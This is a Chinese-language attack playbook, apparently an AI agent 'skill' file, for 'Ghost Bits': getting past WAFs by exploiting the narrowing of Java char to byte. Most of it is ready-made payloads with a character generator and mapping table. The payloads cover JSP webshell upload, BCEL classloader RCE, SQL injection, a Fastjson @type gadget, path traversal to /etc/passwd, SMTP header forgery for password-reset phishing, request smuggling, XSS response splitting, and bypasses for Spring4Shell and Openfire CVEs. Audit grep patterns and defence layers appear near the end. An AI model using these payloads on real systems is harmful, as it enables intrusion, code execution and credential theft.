---
name: ghost-bits-cast-attack
description: >-
  ghost bits 转换攻击——Java 服务把 16 位 char 静默窄化为 8 位 byte，借以绕过 WAF/IDS 做 SQL 注入时用。
category: pwn
layer: technique
tags: [technique, pwn, ghost, bits, cast]
---

# 技能：Ghost Bits / Cast 攻击 — Java char 到 byte 窄化剧本

> **加载判据**：仅适用于 Java 的绕过原语（非独立漏洞类别）。当 (1) Java 后端 (2) 前置 WAF/IDS (3) 菜单含 {SQLi、deser RCE、文件上传、路径遍历、CRLF、请求走私、SMTP 注入} 任一——在宣布"被拦截"前先试 Ghost Bits 变体。根因：Java 把 16 位 `char` 窄化为 8 位 `byte` 时高 8 位被静默丢弃——WAF 看到无害 Unicode，后端重建原始 ASCII 攻击字节。基础模型几乎不会想到此原语。

## 0. 相关路由

Ghost Bits 是*绕过*原语，让其他剧本 payload 重新可用，与适用攻击家族搭配：

- [waf-bypass-techniques](../waf-bypass-techniques/SKILL.md) — 怀疑 Java 后端且 WAF 拦字面 payload 时，这是除经典编码外第一个要试的技术。
- [deserialization-insecure](../deserialization-insecure/SKILL.md) — BCEL ClassLoader 和 Fastjson 的 `\u`/`\x` 转义变体。
- [path-traversal-lfi](../path-traversal-lfi/SKILL.md) — Spring/Jetty/Undertow/Vert.x URL 解码和 `%2>` 十六进制折叠。
- [upload-insecure-files](../upload-insecure-files/SKILL.md) — Tomcat `RFC2231Utility` 的 `filename*` Webshell 上传。
- [request-smuggling](../request-smuggling/SKILL.md) — Apache HttpClient `<= 4.5.9`（HTTPCLIENT-1974/1978）头部 CRLF。
- [crlf-injection](../crlf-injection/SKILL.md) — Angus Mail / Jakarta Mail SMTP 注入、JDK HttpServer 响应拆分。
- [sqli-sql-injection](../sqli-sql-injection/SKILL.md) — Jackson `charToHex` 查表截断，把 SQL 关键字藏在 Unicode 转义中。

进阶：[PAYLOAD_COOKBOOK.md](./PAYLOAD_COOKBOOK.md) — 字节→Ghost 查找表（0x20–0x7E + 0x00/09/0A/0D）、各组件版本矩阵与补丁标识符、Yaklang/Python 单行生成器（`poc.HTTP`/`codec.Encode`/原始 socket）、蓝队"多视图规范化引擎"伪代码。

## 1. 判据与数学

Java `char` 是 16 位无符号整数（UTF-16 码元），线上协议（HTTP/1.1、SMTP、Redis RESP、文件路径、原始字节流）都是面向 8 位字节。正确做法：
```
byte[] bytes = str.getBytes(StandardCharsets.UTF_8);
out.write(bytes);
```
大量遗留代码/框架内部/"快速路径"跳过这步静默窄化，高 8 位被丢弃（即 Ghost Bits）：
```
byte b = (byte) ch;          // 0x966A -> 0x6A
out.write(ch);               // ByteArrayOutputStream.write(int) 保留低 8 位
dos.writeBytes(str);         // DataOutputStream 循环 char->byte 强制转换
int v = ch & 0xFF;           // 显式低字节掩码
```
边界突破时刻 = 视图 A 与视图 B 分歧之时：
```
视图 A（字符串层：WAF/业务校验/日志）见 "陪 阮 严 灵 瘍 瘊 ..." → "无害 Unicode 乱码，放行"
视图 B（字节层：协议/文件系统/解析器/类加载器）见 "j . % u \r \n ..." → "执行危险语义"
```
数学：要让视图 B 看到字节 `T`，任取 `k in 0x01..0xFF`，用 `c = chr((k << 8) | T)` → 每危险字节 255 个候选 Unicode 字符，空间足以绕过任何签名黑名单。

## 2. 三大根因家族

区分家族可同时告诉你*发送何种 payload 形态*和*源码 grep 什么*。

**A — 真实高位截断**（经典 Ghost Bits，字面无条件窄化）：
```java
byte b = (byte) ch;                 // A1 显式强制转换
int v = ch & 0xFF; int v = ch & 255; // A2 位掩码
out.write(ch); baos.write(ch);      // A3 OutputStream.write(int) 只留低 8 位
dos.writeBytes(str);                // A4 DataOutputStream 遍历字符写低字节
String.getBytes(int,int,byte[],int); new StringBufferInputStream(str); raf.writeBytes(str);  // A5 废弃 API
```
典型影响：Tomcat `filename*`、Apache BCEL ClassLoader、Lettuce Redis writer、Angus Mail SMTP CRLF、HTTPCLIENT-1974 头注入。

**B — 位运算折叠**（非法字符折叠为合法）。"快速"hex/base64/字符集解码器用位技巧而非严格范围检查。Jetty `TypeUtil.fromHexDigit`（简化）：
```java
private static int fromHexDigit(char c) {
    int x = c & 0x1F;          // 保留低 5 位
    x += (c >> 6) * 25;
    x -= 16;
    return x;                  // 期望 0..15，但没有范围检查
}
```
输入 `>`(0x3E)：`0x3E & 0x1F = 0x1E = 30`；`(0x3E >> 6) * 25 = 0`；`30 + 0 - 16 = 14 = 0xE` → `%2>` 被静默解析为 `%2E`=`.`。同样代数使 `%2^`/`%2~` 等价于其他 hex 数字。影响：Openfire CVE-2023-32315、GeoServer CVE-2024-36401、通用 URL 解码 WAF 绕过。

**C — 宽松 Unicode 规范化**：解码器接受恰被归类为"数字"的 Unicode 字符，或经 `& 0xFF` 查表映射到 hex 的字符：
```java
Character.digit(c, 16);   // 接受泰文、旁遮普文、全角数字
return sHexValues[ch & 0xff];   // Jackson：用低 8 位索引仅含 ASCII 的表
// '2'(U+FF12) -> '2', 'e'(U+FF45) -> 'e'  全角规范化
```
影响：Fastjson `\u`/`\x` 转义绕过、全角 URL 编码路径遍历、Jackson `charToHex` SQLi 夹带。

## 3. 字符生成器

```python
def ghost(target_byte: int, k: int = 1) -> str:
    """返回一个低 8 位等于 target_byte 的 Unicode 字符。"""
    return chr(((k & 0xFF) << 8) | (target_byte & 0xFF))
candidates = [ghost(0x2E, k) for k in range(1, 256)]   # '.' 的 255 个候选
```
```yak
// Yaklang（用于 poc.HTTP / fuzz）
func ghost(targetByte, k) {
    return string(rune(((k & 0xFF) << 8) | (targetByte & 0xFF)))
}
ghostJ = ghost(0x6A, 0x96)   // "陪"
```
选取判据：避开代理项 `0xD800..0xDFFF`（高字节 0xD8..0xDF，非有效标量值，会在窄化前被 JVM 替换）；优先 Latin-Extended、CJK 统一表意文字、带括号的 CJK 字母/月份、Hangul（UTF-8 干净编码为多字节，WAF 不会识别为 `.`/`/`/`j`）；轮换 `k` 使签名学习无法固定关联。

## 4. 危险字节 → Ghost 字符映射表

WAF 学会示例就换另一个 `k`。紧凑 HTTP 头上下文用 ASCII 变体（`ĉ`/`ȧ`/`ȼ`，单字节 UTF-8 更小）；引导"这只是文本"分类器用 CJK（`阮`/`陪`/`严`）。

| 字节 | Hex | 用途 | Ghost | 码点 |
|---|---|---|---|---|
| `\t` | 0x09 | 头部折叠、解析器混淆 | `ĉ` | U+0109 |
| `\n` | 0x0A | CRLF 注入、日志注入 | `瘊` | U+760A |
| `\r` | 0x0D | CRLF 注入、请求走私 | `瘍` | U+760D |
| ` ` | 0x20 | 头部断行、命令分隔 | `Ġ` | U+0120 |
| `"` | 0x22 | JSON/quoted-printable 字符串截断 | `Ģ` | U+0122 |
| `%` | 0x25 | URL 编码前缀、二次解码 | `严` | U+4E25 |
| `&` | 0x26 | 参数分隔符 | `Ȧ` | U+0226 |
| `'` | 0x27 | SQL 字符串截断 | `ȧ` | U+0227 |
| `(` | 0x28 | EL/SpEL/OGNL 语法 | `Ȩ` | U+0228 |
| `)` | 0x29 | EL/SpEL/OGNL 语法 | `ȩ` | U+0229 |
| `.` | 0x2E | 路径遍历、扩展名 | `阮` | U+962E |
| `/` | 0x2F | 路径分隔符 | `丯` | U+4E2F |
| `0` | 0x30 | hex 数字构造 | `丰` | U+4E30 |
| `1` | 0x31 | hex 数字构造 | `失` | U+5931 |
| `2` | 0x32 | hex 数字构造 | `甲` | U+7532 |
| `3` | 0x33 | hex 数字构造 | `耳` | U+8033 |
| `;` | 0x3B | 命令分隔、头部续行 | `Ȼ` | U+023B |
| `<` | 0x3C | XSS/XML 标签起始 | `ȼ` | U+023C |
| `=` | 0x3D | 参数/头部值 | `Ƚ` | U+023D |
| `>` | 0x3E | XSS/XML 标签结束 | `Ⱦ` | U+023E |
| `@` | 0x40 | Fastjson `@type`、邮件地址 | `ŀ` | U+0140 |
| `a` | 0x61 | 关键字 `class`、字母表 | `ᙡ` | U+1661 |
| `c` | 0x63 | 关键字 `class`、`cmd` | `㹣` | U+3E63 |
| `e` | 0x65 | hex 数字 | `来` | U+6765 |
| `j` | 0x6A | 扩展名 `.jsp` | `陪` | U+966A |
| `l` | 0x6C | 关键字 `class`、`closure` | `౬` | U+0C6C |
| `n` | 0x6E | 关键字 `Runtime`、`union` | `陮` | U+966E |
| `s` | 0x73 | 关键字 `class`、`select` | `⑳` | U+2473 |
| `t` | 0x74 | 关键字 `Runtime`、`type` | `Ŵ` | U+0174 |
| `u` | 0x75 | `\u` 转义引导符 | `灵` | U+7075 |

## 5. 各组件 payload 配方（双视图 = WAF 所见 / 后端执行）

### 5.1 Tomcat `RFC2231Utility` — 文件上传 Webshell（家族 A）
触发：multipart 上传且解析 `Content-Disposition: ... filename*=UTF-8''...`，解码器把每个非百分号字符强转 byte 丢高 8 位。
```
Content-Disposition: attachment; filename*=UTF-8''1.陪sp
Content-Disposition: attachment; filename*="UTF-8''shell.陪sp"
```
| 阶段 | 文件名 |
|---|---|
| WAF/扩展名过滤器 | `1.陪sp`（不是 `.jsp`，放行） |
| Tomcat RFC2231 解码器 | `陪` → 低字节 0x6A → `j` |
| 文件系统 | `1.jsp` / `shell.jsp` |
目标目录固定时用第4节 `阮`/`丯` 加遍历。

### 5.2 Apache Commons BCEL — ClassLoader RCE（家族 A）
触发：`$$BCEL$$...` 类名解析或 `JavaReader`→`ByteArrayOutputStream` 循环。
```java
ByteArrayOutputStream bos = new ByteArrayOutputStream();
JavaReader jr = new JavaReader(new CharArrayReader(userChars));
while ((ch = jr.read()) >= 0) { bos.write(ch); }   // 仅留低 8 位
```
payload：`$$BCEL$$<each-byte-of-class-file-wrapped-in-a-Unicode-char>`。把恶意字节码每个字节包进低 8 位等于该字节的 Unicode 字符。
| 视图 | 内容 |
|---|---|
| WAF | `$$BCEL$$` 后跟看似随机的 CJK，无类签名 |
| BCEL | 标准类文件字节 → JVM `defineClass` → RCE |
蓝队：模式匹配前对每个字符复现 `bos.write(ch)` 语义。

### 5.3 Jackson `charToHex` — SQLi 夹带（家族 C）
触发：Jackson 解析 JSON 字段，值后嵌入 SQL。`sHexValues[ch & 0xFF]` 先掩码再查表：
```java
private static final int[] sHexValues = new int[128];
public static int charToHex(int ch) {
    return sHexValues[ch & 0xFF];   // 先掩码，再查表
}
```
```json
{"q": "\u丰丰耳失 union select 1,2,3 -- "}
{"q":"\u丰丰耳失 union select 1,2,3-- "}
```
| 视图 | 内容 |
|---|---|
| WAF | `\u丰丰耳失 union select ...`（无前导数字） |
| Jackson | `\u0031 union select 1,2,3-- ` → `1 union select…` |
搭配 [sqli-sql-injection](../sqli-sql-injection/SKILL.md) 取 UNION/布尔/时间模板。

### 5.4 Fastjson — `\u` 和 `\x` 转义绕过（家族 B + C）
(a) `\u`：`Character.digit(c,16)` 接受 ASCII 之外 Unicode 数字类别——泰文 `๐-๙`(U+0E50..U+0E59)、旁遮普文 `੦-੯`(U+0A66..U+0A6F)、全角 `０-９`(U+FF10..U+FF19)：
```json
{"\u４_type": "com.sun.rowset.JdbcRowSetImpl", "dataSourceName": "ldap://x"}
```
WAF 见 `\u４_type`（无 `@type` 字面量）；Fastjson 把全角 `４` 规范化为 `4`。
(b) `\x`：`digits[x1] * 16 + digits[x2]`，非法 hex 字符返回默认 0：`\x4_ → '4'(4)*16+'_'(0)=0x40='@'`：
```json
{"\x4_type": "com.sun.rowset.JdbcRowSetImpl", "dataSourceName": "ldap://x"}
```
| 视图 | 字段名 |
|---|---|
| WAF | `\x4_type`（不是 `@type`） |
| Fastjson | `@type` → 触发 JdbcRowSetImpl autotype gadget |

### 5.5 Spring / Jetty / Undertow / Vert.x — URL 解码（家族 A + B）
技巧1（家族 A 字符替换）：`/api/v1/data?file=阮丯阮丯etc丯passwd` = 字节层 `../../etc/passwd`；变体 `/api/data?file=阮丯阮丯etc丯passwd`。
技巧2（家族 B `%2>` 折叠，Jetty `TypeUtil.fromHexDigit`）：`/setup/setup-s/%2>%2>/log.jsp` = 解码后 `/setup/setup-s/../log.jsp`。
单独用任一技巧即可绕过多数签名 WAF；组合用连"先规范化再匹配"、只看 ASCII 百分号三元组的规则也能绕过。
Spring CVE-2025-41242 链（`StringUtils.uriDecode`，PR #34673 修补）：
```
输入:  阮严灵丰丰甲来   (.)(%)(u)(0)(0)(2)(e)
窄化:  .%u002e
解码:  ..
结果:  任意文件读取；GET /resources/阮严灵丰丰甲来/secret.properties
```
| 阶段 | 路径 |
|---|---|
| Spring `isInvalidPath()` | `.%u002e` — 无字面 `..`，放行 |
| 后端文件解析 | `%u002e` 解码为 `..` → 遍历 |

### 5.6 Angus Mail / Jakarta Mail — SMTP 注入（家族 A）
触发：从用户可控字符串构建 SMTP 信封/头，内部 `ASCIIUtility` 执行：
```java
byte b = (byte) ch;           // 16 位 char 被静默窄化
```
把 CRLF 夹带为 `瘍瘊`：
```
hacker@evil.com瘍瘊Subject: Password reset code瘍瘊To: target@victim.com瘍瘊瘍瘊Your code is 1234
From: hacker@evil.com瘍瘊Subject: Reset瘍瘊To: victim@org.com瘍瘊瘍瘊Your code is 1234
to=victim@org.com瘍瘊Subject: Reset code瘍瘊To: attacker@evil.com瘍瘊瘍瘊Your code is 1234
```
| 视图 | 解析 |
|---|---|
| 应用校验 | 含奇怪 CJK 的单一 `From` 值 |
| SMTP 服务器 | 五行独立头 + 正文，完全伪造 |
真实影响：Jira 式 CVE-2025-57733 密码重置劫持、Confluence 域名白名单绕过。搭配 [crlf-injection](../crlf-injection/SKILL.md)。

### 5.7 Apache HttpClient `<= 4.5.9` — 请求走私（家族 A）
HTTPCLIENT-1974 / HTTPCLIENT-1978：头值经 `OutputStreamWriter` 窄化写出，`瘍瘊` 输出原始 `\r\n`：
```
X-Auth-Token: 1瘍瘊POST /admin HTTP/1.1\r\nHost: internal\r\nContent-Length: 0\r\n\r\nGET /public HTTP/1.1
```
| 跳点 | 看到的内容 |
|---|---|
| 前端代理/WAF | 一个带很长 `X-Auth-Token` 的请求 |
| 源站 | 两个请求；第二个是管理员 POST |
确认 desync 后见 [request-smuggling](../request-smuggling/SKILL.md) 选前缀攻击。

### 5.8 JDK HttpServer — 响应拆分（CVE-2026-21933，家族 A）
`com.sun.net.httpserver` 写入器对每个字符低字节转换，用户输入反射进响应头：
```
Custom: Cu瘍瘊Content-Type: text/html瘍瘊Content-Length: 33瘍瘊瘍瘊<script>alert(1)</script>
?ref=Cu瘍瘊Content-Type:text/html瘍瘊Content-Length:33瘍瘊瘍瘊<script>alert(1)</script>
```
服务器发两个逻辑响应；第二个带攻击者所选正文 → 存储型 XSS、缓存投毒、SSO 重定向链。

### 5.9 其他受影响组件（家族 A 不同 sink）
- **Lettuce（Redis 客户端）**：夹带 `\r\n` 进 RESP 帧 → 命令注入；串链 `CONFIG SET dir`+`SAVE` → SSRF 到 RCE。
- **Jodd `FileNameUtil`**：`阮`/`丯` 路径遍历（内部写循环窄化）。
- **XMLWriter**：属性值/文本节点经低字节写 → 标签名注入，XXE/XSS 跳板。
- **ActiveJ HTTP**：CRLF，形态同 5.7/5.8。**Vert.x `MultipartParser`**：家族 A。
版本矩阵与完整 payload 骨架见 [PAYLOAD_COOKBOOK.md](./PAYLOAD_COOKBOOK.md)。

## 6. 已知 CVE 绕过配方（仅用于 CVE 已补丁但服务前仍有 WAF 时）

- **Openfire CVE-2023-32315** 认证绕过（B）：公开绕过 `GET /setup/setup-s/%u002e%u002e/%u002e%u002e/log.jsp`；Ghost 折叠 `GET /setup/setup-s/%2>%2>/%2>%2>/log.jsp`。每个 `%2>` 经 Jetty 宽松 hex 解码折叠为 `%2E`=`.`，从不向 WAF 发 `..` 或 `%2e`。
- **GeoServer CVE-2024-36401** `Runtime` RCE（B）：WAF 拦 `Runtime`，注入折叠字符 `Ru%6>time`（`%6>`→`%6E`→`n`）→ 表达式求值器见 `Runtime` 而 WAF 从未见。
- **Spring4Shell CVE-2022-22965** 类加载器链（A）：必需 `class.module.classLoader...`，WAF 拦字面 `class`：
```
Content-Disposition: form-data; name*="㹣౬ᙡ⑳.module.classLoader.resources..."
Content-Disposition: form-data; name*="㹣౬ᙡ⑳.module.classLoader..."
```
| 组件 | 字符 | 码点 | 低字节 |
|---|---|---|---|
| `c` | `㹣` | U+3E63 | 0x63 |
| `l` | `౬` | U+0C6C | 0x6C |
| `a` | `ᙡ` | U+1661 | 0x61 |
| `s` | `⑳` | U+2473 | 0x73 |
Spring 参数名解析器窄化回 `class`。
- **Spring CVE-2025-41242**（A+B）：见 5.5，`阮严灵丰丰甲来`→`.%u002e`→"先校验后解码"后成 `..`。
- **Jakarta Mail CVE-2025-57733** Jira 式邮件劫持（A）：`to=victim@org.com瘍瘊Subject: Reset code瘍瘊To: attacker@evil.com瘍瘊瘍瘊Your code is 1234`。邮件带有效 SPF/DKIM/DMARC 离开公司 SMTP 服务器，`To:`/`Subject:` 攻击者控制 → 高保真钓鱼。

## 7. 检测判据（决策树压缩）

后端非 Java → 停止，Ghost Bits 不适用。Java 且 WAF/IDS/输入过滤器拦字面 payload → 继续；否则直接用字面 payload。按 sink 选配方：multipart 上传→5.1（Tomcat filename*）；JSON 反序列化→5.3（Jackson）/5.4（Fastjson）；类加载器/BCEL→5.2；URL 路径/参数→5.5 + 家族 B `%2>`；头反射→5.7/5.8；邮件→5.6；Redis/RESP/XML/RPC→5.9。先用单次非破坏性替换探测（换一个字符，观察四项差异：状态码、响应长度、头回显、错误消息/耗时），出现可观察差异→升级为替换所有被拦截字符并串链到所链接剧本。

Java 判据：Server 头、错误页面、JSESSIONID、`.do`/`.action`、WebGoat 式堆栈跟踪、`X-Powered-By`、`X-Frame-Options` 带 Tomcat 默认值。原则：Ghost Bits 无用则避免，前置条件成立则始终尝试。

## 8. SAST / 代码审计特征

搜所有项目仓库、所有能 shade 的依赖、任何已部署设备的 `lib/`。三层优先级：
```
L1 直接窄化（家族A）: \(byte\)\s*\w+ | &\s*0[xX][fF][fF] | &\s*255 | \.write\(\s*[a-zA-Z_]\w*\s*\) | writeBytes\s*\( | StringBufferInputStream | String\.getBytes\s*\(\s*int | RandomAccessFile.*writeBytes
L2 宽松 hex/数字解码（家族B+C）: Character\.digit\s*\( | fromHexDigit | convertHexDigit | fromHex\s*\( | uriDecode | URLDecoder\.decode | sHexValues\[ | & 0x1F\)\s*\+\s*\(.*>>.*\) \* 25
L3 高风险包装器与可达性: RFC2231 | JavaReader | ASCIIUtility | LineParser | ChunkedDecoder | charToHex | encodeUTF8
```
首轮 grep：
```
grep -RnE '\(byte\)\s*\w+|& 0[xX][fF][fF]|writeBytes|baos\.write\(\w+\)' src/
grep -RnE 'Character\.digit|fromHexDigit|charToHex|uriDecode' src/
```
五维风险模型（风险更高情形）：输入控制=`HTTP 参数/头/文件名/JSON key/邮件地址`；校验=拒绝/允许列表在窄化点*之前*运行；窄化时机=转换发生在安全检查之后；语法目标=结果进入 `URL/SMTP/HTTP/Redis/文件系统/SQL` 语法；二次解码=之后还有 `Base64/URL 解码/JSON 反转义/%u`。公式：`attacker-controlled + check-before-narrow + result-in-protocol-syntax + later-redecoding = 高危`。

## 9. 差分测试工作流

黑盒发现新 sink（红队）或验证修复（蓝队）。1. 每次只挑一个危险字节 T（如 0x2E=`.`）。2. 生成候选集 `C = { chr((k << 8) | T) for k in 1..255 }`，丢弃代理项 `0xD8XX..0xDFXX`。3. 对 C 中每个候选 c：在选定位置发无害请求，同位置发字面量 T，比较四项可观察量——状态码、响应体长度、响应体内容哈希/diff、服务端日志行。4. 若某候选响应与 T 等价但不同于中性字符（如 `X`）→ 找到窄化 sink。5. 对下一 T 重复：`0x2E('.') 0x2F('/') 0x25('%') 0x40('@') 0x0D('\r') 0x0A('\n') 0x6A('j') 0x73('s') 0x6C('l') 0x61('a') 0x63('c') 0x22('"') 0x27(''')`。6. 按组件聚类（Server 头、错误堆栈）——一个 sink 通常意味整个框架版本都有漏洞。协议无关：上传器、搜索端点、邮件撰写器、Redis 缓存均适用。

## 10. 防御意识（五层，缺一不可，单层可绕过）

| 层级 | 措施 |
|---|---|
| 源代码 | 禁手写 `(byte) ch`、`& 0xFF`、`out.write(ch)`、`writeBytes`；协议字段用 `getBytes(StandardCharsets.UTF_8)` 或严格 ASCII 允许列表 |
| 解码器 | 拒绝非法输入；绝不把未知 hex/Unicode 数字/Base64 字符默认折叠为 0 或低 8 位 |
| 校验顺序 | 先规范化再校验：严格解码→Unicode NFC/NFKC→协议规范化（URL `..` 解析、`File.getCanonicalPath`）→安全检查→执行 |
| 协议字段 | 严格允许列表（HTTP 头值/SMTP 信封/URL 路径/文件名/JSON key/XML 标签）；头或地址中拒绝 CR/LF |
| WAF/IDS | 多视图规范化：同时检查原始、`(char)&0xFF`、URL 解码、Unicode-NFKC 视图，任一视图含原始所无危险语义即告警 |

蓝队嗅探：日志中协议语法期望 ASCII 处（文件名/头值/邮件地址）出现 CJK/Latin-Extended；请求 HEX dump 中协议分隔符附近出现 `0x20..0x7E` 之外字节；渗透报告"奇怪 200"而监控未标记——Java 栈中 Ghost Bits 是 2025-2026 造成该模式的最常见原因。

## 11. 关键 payload 速查

```
ghost(T,k) = chr(((k & 0xFF) << 8) | (T & 0xFF))   # 避开 k in 0xD8..0xDF
Content-Disposition: attachment; filename*="UTF-8''shell.陪sp"     # → shell.jsp
$$BCEL$$<each-byte-of-class-file-wrapped-in-a-Unicode-char>
{"q":"\u丰丰耳失 union select 1,2,3-- "}                          # → "1 union select…"
{"\x4_type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://x"}
GET /api/data?file=阮丯阮丯etc丯passwd
GET /setup/setup-s/%2>%2>/log.jsp
GET /api?cmd=Ru%6>time
Content-Disposition: form-data; name*="㹣౬ᙡ⑳.module.classLoader..."
GET /resources/阮严灵丰丰甲来/secret.properties                    # → ../%u002e
From: hacker@evil.com瘍瘊Subject: Reset瘍瘊To: victim@org.com瘍瘊瘍瘊Your code is 1234
X-Auth-Token: 1瘍瘊POST /admin HTTP/1.1\r\nHost: internal\r\nContent-Length: 0\r\n\r\nGET /public HTTP/1.1
?ref=Cu瘍瘊Content-Type:text/html瘍瘊Content-Length:33瘍瘊瘍瘊<script>alert(1)</script>
```

补丁/升级基线（依赖版本号前确认厂商公告）：Apache Commons BCEL >= 6.12.0、Fastjson 2.x 最新版、Apache HttpClient >= 4.5.10（或迁移 5.x）、GeoServer >= 2.28.3、Openfire >= 5.0.4。
